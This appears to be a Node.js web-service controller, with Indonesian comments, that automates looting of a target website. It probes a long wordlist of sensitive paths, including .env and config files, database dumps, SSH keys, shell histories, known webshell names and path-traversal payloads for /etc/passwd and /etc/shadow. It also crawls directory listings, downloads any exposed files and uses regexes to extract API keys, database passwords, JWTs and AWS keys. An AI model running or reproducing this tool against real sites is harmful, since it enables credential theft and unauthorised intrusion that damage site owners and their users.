const axios = require('axios');
const fs = require('fs');
const path = require('path');
const cheerio = require('cheerio');

// ========== WORDLIST GABUNGAN (SEMUA ENTRI) ==========
const WORDLIST = [
    // Dari EXTRA_WORDLIST
    'broadcaster.sql',
    'storage/logs/laravel.log',
    'php_errors.log',
    'artisan',
    'server.php',
    'composer.json',
    'package.json',
    'storage/framework/sessions/',
    'storage/framework/cache/',
    'adminer.php',
    'pma/',
    'sqladmin/',
    'dbadmin/',
    'backup/',
    'temp/',
    'tmp/',
    'logs/',
    'log/',
    'debug/',
    'error_log',
    'access_log',
    'wp-content/debug.log',
    '.git/logs/HEAD',
    '.git/refs/heads/master',
    '.env.staging',
    '.env.production',
    '.env.local',
    '.env.dev',
    'config/database.php',
    'app/config/parameters.yml',
    'application/config/database.php',
    'includes/config.php',
    'inc/config.php',
    'settings.php',
    'configuration.php',
    'joomla-config.php',
    'dump.sql',
    'db_dump.sql',
    'mysql.sql',
    'postgres.sql',
    'full_backup.sql',
    'site_backup.sql',
    'backup.tar',
    'backup.tgz',
    'site.tar.gz',
    'www.tar.gz',
    'credentials.txt',
    'secrets.txt',
    'api_keys.txt',
    'tokens.txt',
    '.htpasswd',
    '.htaccess',
    'robots.txt',
    'sitemap.xml',
    'crossdomain.xml',
    'clientaccesspolicy.xml',

    // Config files
    '.env', '.env.prod', '.env.local', '.env.backup', '.env.old',
    'config.json', 'config.php', 'configuration.php', 'settings.php',
    'wp-config.php', 'wp-config.bak', 'joomla-config.php',

    // Database dumps
    'dump.sql', 'backup.sql', 'db.sql', 'database.sql', 'backup_db.sql',
    'db_backup.sql', 'mysql.sql', 'postgres.sql', 'mongo.dump',

    // Archives
    'backup.zip', 'backup.tar.gz', 'backup.7z', 'site.zip', 'www.zip',
    'htdocs.zip', 'public_html.zip', 'full_backup.zip',

    // Credentials
    'passwords.txt', 'credentials.txt', 'secrets.txt', 'api_keys.txt',
    'tokens.txt', 'auth.txt', '.htpasswd', '.htaccess',

    // Shell & backdoor
    'shell.php', 'c99.php', 'r57.php', 'wso.php', 'b374k.php',
    'webshell.php', 'backdoor.php', 'cmd.php', 'eval.php',

    // Logs
    'error.log', 'error_log', 'debug.log', 'laravel.log',
    'access.log', 'access_log', 'system.log', 'php_error.log',

    // Git & VCS
    '.git/config', '.git/HEAD', '.git/index', '.git/logs/HEAD',
    '.svn/entries', '.svn/wc.db', '.hg/store',

    // SSH Keys
    'id_rsa', 'id_rsa.pub', 'id_ecdsa', 'id_ed25519',
    'authorized_keys', 'known_hosts',

    // History files
    '.bash_history', '.zsh_history', '.mysql_history',
    '.node_repl_history', '.python_history',

    // API endpoints
    'api/', 'api/v1/', 'api/v2/', 'swagger.json', 'openapi.json',
    'swagger-ui/', 'graphql/', 'rest/',

    // Admin panels
    'admin/', 'administrator/', 'cpanel/', 'webmail/', 'phpmyadmin/',
    'pma/', 'mysql/', 'adminer.php', 'dashboard/', 'manager/',

    // Payment
    'paypal/', 'stripe/', 'midtrans/', 'xendit/', 'payment/',

    // LFI payloads
    '../../../../etc/passwd',
    '../../../../etc/hosts',
    '../../../../etc/shadow',
    '../../../../.env',
    '../../../../wp-config.php',
    '../../../../config.php',
    '../../../../../../../../var/log/apache2/access.log',
    '..\\..\\..\\..\\wp-config.php',
    '..\\..\\..\\..\\.env'
];

// ========== DEEP SCAN ==========
async function deepScan(baseUrl, timeout = 10000) {
    const results = [];
    const concurrency = 10;
    
    for (let i = 0; i < WORDLIST.length; i += concurrency) {
        const batch = WORDLIST.slice(i, i + concurrency);
        const promises = batch.map(async (word) => {
            const fullUrl = baseUrl.endsWith('/') ? baseUrl + word : baseUrl + '/' + word;
            try {
                const startTime = Date.now();
                const response = await axios.get(fullUrl, {
                    timeout: timeout,
                    headers: {
                        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
                        'Accept': '*/*',
                        'Accept-Language': 'en-US,en;q=0.9',
                        'Connection': 'keep-alive'
                    },
                    validateStatus: (status) => status < 500
                });
                
                if (response.status === 200) {
                    const content = typeof response.data === 'string' ? response.data : JSON.stringify(response.data);
                    const isHtml = content.includes('<!DOCTYPE') || content.includes('<html');
                    
                    results.push({
                        url: fullUrl,
                        status: response.status,
                        size: content.length,
                        type: isHtml ? 'html' : 'raw',
                        preview: content.substring(0, 300) + (content.length > 300 ? '...' : ''),
                        time: Date.now() - startTime
                    });
                    
                    console.log(`[+] FOUND: ${fullUrl} (${content.length} bytes)`);
                }
            } catch (e) {
                // Silent skip
            }
        });
        
        await Promise.all(promises);
    }
    
    return results;
}

// ========== EKSTRAK LINK DARI HALAMAN INDEX OF ==========
async function extractIndexLinks(baseUrl) {
    const links = [];
    try {
        const response = await axios.get(baseUrl, {
            timeout: 10000,
            headers: { 'User-Agent': 'Mozilla/5.0' }
        });
        const $ = cheerio.load(response.data);
        
        $('a').each((i, el) => {
            let href = $(el).attr('href');
            if (href && href !== '../' && href !== '/' && !href.startsWith('?')) {
                const fullUrl = baseUrl.endsWith('/') ? baseUrl + href : baseUrl + '/' + href;
                if (!links.includes(fullUrl) && !href.includes('Parent Directory')) {
                    links.push(fullUrl);
                }
            }
        });
    } catch (e) {}
    return links;
}

// ========== EXTRACT CREDENTIALS ==========
function extractCredentials(content) {
    const patterns = {
        apiKeys: /(api[_-]?key|apikey|api_token)[\s]*[=:][\s]*['"]?([a-zA-Z0-9_\-]{16,})/gi,
        dbPasswords: /(db_?password|dbpass|mysql_pass)[\s]*[=:][\s]*['"]?([^'"\s]+)/gi,
        jwtTokens: /(jwt|token|bearer)[\s]*[=:][\s]*['"]?(eyJ[a-zA-Z0-9_\-=]+\.[a-zA-Z0-9_\-=]+\.?[a-zA-Z0-9_\-=]*)/gi,
        awsKeys: /(AKIA|ASIA)[A-Z0-9]{16}/g,
        privateKeys: /-----BEGIN (RSA|DSA|EC|OPENSSH) PRIVATE KEY-----/g
    };
    
    const found = {};
    for (const [key, pattern] of Object.entries(patterns)) {
        const matches = content.match(pattern);
        if (matches) found[key] = matches.slice(0, 5);
    }
    return found;
}

// ========== MAIN CONTROLLER ==========
async function dumpController(req, res) {
    const { url, read, fileUrl, extract } = req.body;
    
    // Mode baca file
    if (read === true || read === 'true') {
        const target = fileUrl || url;
        try {
            const response = await axios.get(target, {
                timeout: 15000,
                headers: { 'User-Agent': 'Mozilla/5.0' }
            });
            const content = typeof response.data === 'string' ? response.data : JSON.stringify(response.data);
            const credentials = extract === true ? extractCredentials(content) : null;
            
            return res.json({
                success: true,
                url: target,
                size: content.length,
                content: content.length > 10000 ? content.substring(0, 10000) + '...[TRUNCATED]' : content,
                credentials: credentials
            });
        } catch (e) {
            return res.status(404).json({ error: e.message });
        }
    }
    
    // Mode scan
    if (!url) {
        return res.status(400).json({ error: 'URL diperlukan, Bos!' });
    }
    
    console.log(`[DUMP] Scanning: ${url}`);
    
    let results = await deepScan(url);
    
    // Coba ambil link dari halaman index of (jika ada)
    const indexLinks = await extractIndexLinks(url);
    if (indexLinks.length > 0) {
        console.log(`[DUMP] Found ${indexLinks.length} links from index page`);
        for (const link of indexLinks.slice(0, 30)) {
            const subResults = await deepScan(link);
            results.push(...subResults);
        }
    }
    
    const foundFiles = results.filter(r => r.status === 200);
    
    // Ekstrak kredensial dari file yang ditemukan
    const extractedCreds = [];
    for (const file of foundFiles.slice(0, 10)) {
        const creds = extractCredentials(file.preview);
        if (Object.keys(creds).length > 0) {
            extractedCreds.push({
                url: file.url,
                credentials: creds
            });
        }
    }
    
    res.json({
        success: true,
        target: url,
        scanned: WORDLIST.length,
        found: foundFiles.length,
        files: foundFiles.map(f => ({
            url: f.url,
            size: f.size,
            type: f.type,
            preview: f.preview
        })),
        extracted_credentials: extractedCreds,
        timestamp: new Date().toISOString()
    });
}

module.exports = { dumpController };
